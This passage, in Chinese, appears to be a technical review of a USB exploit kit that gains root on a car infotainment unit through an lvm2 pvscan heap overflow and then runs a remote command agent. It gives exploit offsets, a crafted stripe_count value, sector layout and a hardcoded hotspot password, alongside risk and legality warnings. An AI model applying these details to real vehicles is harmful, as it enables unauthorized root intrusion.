- `pvscan` 是 udev 临时拉起的进程，崩溃只影响该次事件；但**无任何重试/回滚**，命中不了就停留在“只有事件无 marker/无 agent”。
- 文件自述证据仅覆盖“一次成功、候选 0”，未给出多次重复成功率、失败样本、冷启动/热插拔差异。

**agent 通道**
- 串行单命令：同一时刻只保留最新一条命令；`/cmd` 会立刻清零上一命令的输出与状态；
- 命令上限 480 字节（超出直接截断，可能截断多字节字符/引号导致语法错）；
- 输出上限 16 KiB（32 扇区），超出部分被截掉；`dd` 按 512 B 块写、尾块补零，输出中若含 NUL 会被 `/out` 截断（`g_out_view[olen]=0` 后按 C 字符串返回）；
- 无超时/无强杀：若命令挂起（如 `sleep 1000`、等待输入的交互式程序），agent 循环被阻塞，后续命令全部积压不执行，`/ui` 约 150 s 后报 timeout；
- 轮询间隔 1 s → 命令从下发到执行有 0~1 s 固有延迟；每个命令固定产生多次扇区写（标志位 + 输出 + 状态）；
- 命令 id 是 `esp_random()` 的 32 位随机数，理论上可能重复（此时 agent 的 `[ "$id" != "$last" ]` 会跳过该命令，须重发）；`id` 为空时忽略；
- 依赖 `dd`/`blockdev` 等工具与可写 `$T`；若都不可用，走 shell 变量分支，输出保真度下降；
- USB 重新枚举/车机休眠唤醒后：gadget 复位、`g_cmd_sector/g_out/g_stat` 清空，但车机侧 agent 进程可能仍在（指向旧的内核设备节点）或随 usb-storage 断连而 I/O 阻塞；重新枚举若再次触发 udev `pvscan`，可能拉起**第二个 agent 实例**——两个实例共享同一命令信箱且各自维护 `last`，会造成同一命令被执行两次；包内没有防重入/单实例锁（`.lvmagent.pid` 只写不查）。

**固件/遥测**
- 事件环仅 160 条：agent 每轮 1 读（131200）+ 1 写（131416）= 2 条/秒，约 80 秒即覆盖一圈，长会话没法靠 `/events` 还原历史；
- 只捕获 `g_out`、`g_stat` 两个区域的写入内容；131400+ 的进度标志与 loader 的 `131329` 只能看到“发生过写”，看不到内容；`/marker` 已不存在；
- `/` 的 `read_mda` 定义是“与 4096..10752 有交集的读”，无法区分读的是 seqno 1 残留还是 seqno 2 活动元数据；
- 所有状态只在 RAM，断电/复位即失；无日志落盘、无时间戳同步（`millis()` 自开机起算）。

---

## 9. 在 2026.26.300.12 上的可用性评估

**支持“可用”的证据（均来自包内自述，非独立验证）**

- `CAR_ROOT_EVIDENCE.md`：目标真车内核 `Linux infoz 5.4.302-INFOZ #1 SMP PREEMPT … x86_64`；触发规则 `69-dm-lvm.rules:87` → `/usr/sbin/lvm pvscan --cache --listvg --checkcomplete --vgonline --autoactivation event --udevoutput --journal=output /dev/sda`；胜出候选 `B_66030`（`cmd->archive_params = cmd+0x7d88`、`cmd->backup_params = cmd+0x7da8`、`cmd->filter = cmd+0x66030`、udev env 32）；汇总 JSON 显示 `reads:90, writes:1, read_sector0:true, read_label:true, read_mda:true, read_other:true, marker:true`；LBA 131072 读回 `MARKER-7f3a9 / uid=0(root) gid=0(root) / Linux infoz 5.4.302-INFOZ …`。
- 这说明：**（1）** 300.12 的 udev 确实会对该 U 盘跑 root `pvscan`；**（2）** 300.12 的 lvm2 确为可利用的 2.03.31 构建，且 B 布局/0x66030/env32 的这套参数在那一台车上成立；**（3）** 从 `pvscan` 解析到执行扇区 0 脚本的整条链在该车一次跑通。

**需要打折扣的地方**

1. 证据是**单次、自述、截断的**（只有一段 JSON 与 512 字节 marker），没有 `/events` 全文、没有 `dmesg`/udev 日志、没有失败记录，无法从包内判断成功率与可重复性。
2. 证据对应的 blob（`9712955f…`，marker 版）与**当前固件编译的 blob（`2c04da17…`，agent loader 版）不是同一个文件**；两者 LBA 1..20 相同（元数据一致，exploit 部分等价），差异只在扇区 0 的 438 字节。因此“marker 能写回”可外推到“agent loader 能被 exec”，但“agent 版 + 当前固件（HTTP 通道、setsid、O_DIRECT 轮询）在真车端到端跑通”**没有随包证据**；且旧证据的 `marker` 字段在新固件里已无对应捕获逻辑，不能拿旧 JSON 直接当新固件验收。
3. README 里“自动轮询 44 候选”的能力在现固件中已不存在；若目标车是不同 rootfs 变体（A 布局）或 `cmd->filter` 偏移落在 0x66030 以外，**现在需要改代码重烧**（把 `usb_blob_cmd.h` 换成对应候选，或恢复候选轮询）。
4. 现有证据只覆盖“插上时车机处于可枚举、udev 正常工作的状态”；未覆盖车机休眠、USB 口复用（如同时是充电/数据复用口）、其它 USB 设备竞争 `/dev/sda` 等情形。

**综合判断**：在“与证据同一台/同一软件版本的 2026.26.300.12 车机、USB-C 口为数据口、udev/lvm 未被改动”的前提下，**该包所载的 `B_66030` 配置有文件内自证的成功先例，可用性具备较强依据**；但它是**版本/布局绑定的一次性利用**，不是通用解法；对“任意一台 300.12”只能算“很可能”，不能算“确定”。只要 OTA 升级 lvm2/udev/内核（尤其内核引入 `DISKSEQ` 或 lvm2 修复该越界），或车机 rootfs 是 A 布局，就会失效。

---

## 10. 稳定性与潜在风险评估

**稳定性（对车机与固件）**

- **堆越界写本质上是“盲打”**：命中时控制流被引到执行扇区 0；未命中时 `pvscan` 大概率 SIGSEGV。它运行在 udev 的热插拔 worker 上，反复崩溃可能表现为 udev 事件处理超时/重试、`dmesg` 刷错误、日志膨胀；目前没有证据表明会影响车机其它进程或驱动，但**不能排除**在同一 udev worker 上下文中误伤相邻堆对象导致异常文件写入/异常子进程调用。
- **不能排除对车机持久存储的间接写入**：虽然 gadget 本身不落盘、车机也不把该 U 盘挂载，但被劫持的是有 root 权限、带 `archive/backup` 逻辑的 lvm 进程；若探索性命令在车机上执行（如 `lvchange`/`vgchange`/写 `/etc/lvm`），可能留下 `/etc/lvm/archive`、`/etc/lvm/backup` 或 `/run/lvm` 下的文件（agent 脚本本身还会写 `$T/.lvmagent.pid`、`$T/.lvm.out`）。这属于“用了 root 之后才会发生”的副作用，不是 exploit 自动产生的。
- **USB/Wi-Fi 供电**：板子从车机 USB-C 取 5V，Wi-Fi AP 发射峰值电流较大；README 自己提示可能掉电/重启；掉电会让 U 盘突然从总线消失，可能触发车机侧 usb-storage 错误与 udev remove 事件。
- **多实例/重复执行**：每次 USB 重新枚举若再次触发 `pvscan`，可能叠加多个 agent 进程，重复执行同一命令（见 §8），对幂等性差的命令（写文件、`rm`、挂载）有实际风险。
- **常驻轮询开销**：`blockdev --flushbufs` + O_DIRECT 读 + 3~5 次写入/秒，只要插着就持续产生 USB SCSI 事务；长时间插着会拖慢 USB 总线并刷满事件环。

**安全与合规风险**

- **无鉴权的 root 后门**：热点口令硬编码在固件与 README 中（`lvmtest123`），HTTP 明文、无 token/来源校验，`/cmd` 用 GET 也能触发；热点覆盖范围内任何知道口令的人都能以 root 在车机上执行任意命令并读取输出。**使用后若不及时拔掉/断电，等于把 root shell 留在车上。**
- **取证/留痕**：`/tmp/lvm-pwned`、`$T/.lvmagent.pid`、`$T/.lvm.out`、udev/lvm 日志、`dmesg` 中的 pvscan 崩溃记录都可能成为痕迹；而 `g_*` 状态全在 ESP32 RAM，掉电即失。
- **车辆与保修**：该操作属于对车机固件/系统的非授权修改（即使车辆为本人所有），可能违反车辆软件许可、保修条款及部分地区车辆网络安全法规（如 UN R155 及国内相应合规要求）；对非自有车辆使用涉嫌违法。
- **人身与行车安全**：虽然 sketch 未触碰 CAN/RS485、也不修改行驶相关 ECU，但车机属于整车电气/信息娱乐系统的一部分；供电取电、USB 热插拔、root 进程崩溃均可能引起车机重启、黑屏或功能异常。**不要在行车过程中操作**；建议只在台架/QEMU/隔离车辆上验证。
- **供应链/二手风险**：这类“插上就提权”的 USB 设备同样可被他人用于物理接触式攻击；同一固件版本的车主应关注 lvm2 修复与 USB 口物理防护。

---

## 11. 附：核对清单（供自查）

| 检查项 | 结果 |
|---|---|
| `B_66030_v3.img.gz` 解压 128 MiB，sha256 = `5246e502…4a4c` | ✅ 与证据一致，非零扇区 15 个（0,1,8..20） |
| `B_66030_v3_blob.bin` sha256 = `9712955f…18aa`，= 镜像前 10,752 B = `usb_candidates[0]` | ✅ |
| `usb_blob_cmd.h` 还原 10,752 B，sha256 = `2c04da17…22c` = `B_66030_agent.img.gz` 头部 | ✅；与 B_66030 仅扇区 0 不同 |
| `usb_blob.h` = `e300_carfix_v3.img.gz` 头部（`602fabf4…`），与基准仅 16 字节元数据差异 | ✅ |
| `usb_blob_ref6.h`（`0e9b7d9f…`）与基准仅 17 字节元数据差异，无对应 `.img.gz` | ✅ |
| `usb_candidates.h` 44 个 blob，名字/哈希与 `candidates.txt` 一致，pe49 = F − 0x230 | ✅ |
| 元数据 `stripe_count=357913942`（0x15555556，×12 = 2^32+8）、`stripes` 实际 62 项 | ✅ |
| 当前 `.ino` 实际 include `usb_blob_cmd.h`、`AGENT_LBA=131072`、`CMD_LBA=131200`、`OUT_LBA=131264`、`STAT_LBA=131328`、`AGENT_SCRIPT` 1777 B | ✅ |
| README/证据中 `/marker`、`marker`、`cand/found/auto`、`usb_blob.h`、LBA 256..271 等描述与现固件不符 | ✅（见 §6） |
| 未执行、未烧录、未修改包内任何文件 | ✅（仅解压到 `_inspect/` 做字节级解析） |
